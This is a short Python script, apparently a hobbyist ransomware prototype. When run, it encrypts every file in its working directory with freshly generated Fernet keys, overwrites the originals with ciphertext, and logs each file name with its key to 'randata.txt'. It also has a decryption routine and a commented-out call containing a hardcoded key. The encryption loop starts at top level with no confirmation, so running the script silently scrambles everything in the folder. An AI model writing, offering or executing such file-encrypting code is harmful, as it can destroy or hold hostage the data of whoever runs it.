import os
import base64
import binascii
from cryptography.fernet import Fernet, InvalidToken

def GENERATE_KEY():
    key = Fernet.generate_key()
    return key

def ENCRYPT(content):
    salt = os.urandom(16)
    fernet_key = GENERATE_KEY()
    fernet = Fernet(fernet_key)
    crypt_text = fernet.encrypt(content.encode('utf-8'))
    return base64.urlsafe_b64encode(salt + crypt_text).decode(), fernet_key

def DECRYPT(content, key):
    try:
        data = base64.urlsafe_b64decode(content)
        if len(data) < 16:
            return None

        salt, crypt_text = data[:16], data[16:]
        fernet = Fernet(key)
        return fernet.decrypt(crypt_text).decode('utf-8')

    except (binascii.Error, ValueError, InvalidToken):
        return None
    except Exception as e:
        print(f"Unexpected error in DECRYPT: {e}")
        return None

def ENCRYPT_FILES(file_name):
    with open(file_name, 'r') as file:
        content = file.read()

    encrypted_data, key = ENCRYPT(content)

    with open(file_name, 'w', encoding='utf-8') as file:
        file.write(encrypted_data)

    GENERATE_LOG(file_name, key)

def DESCRYPT_FILES(file_name, key):
    with open(file_name, 'r') as file:
        encrypted_data = file.read()

    descrypted_data = DECRYPT(encrypted_data, key)

    with open(file_name, 'w', encoding='utf-8') as file:
        file.write(descrypted_data)

def GENERATE_LOG(file_name, key):
    with open('randata.txt', 'a') as file:
        file.write(f'"{file_name}" - {key}\n')


for i in os.listdir():
    if i == 'main.py' or i == 'randata.txt':
        pass
    else:
        file = os.path.abspath(i)
        ENCRYPT_FILES(file)

#DESCRYPT_FILES('ronaldo.db', b'jOZnO64tDXcgO2i07JgFsrMNqmE826Cp6QBySNFvChg=')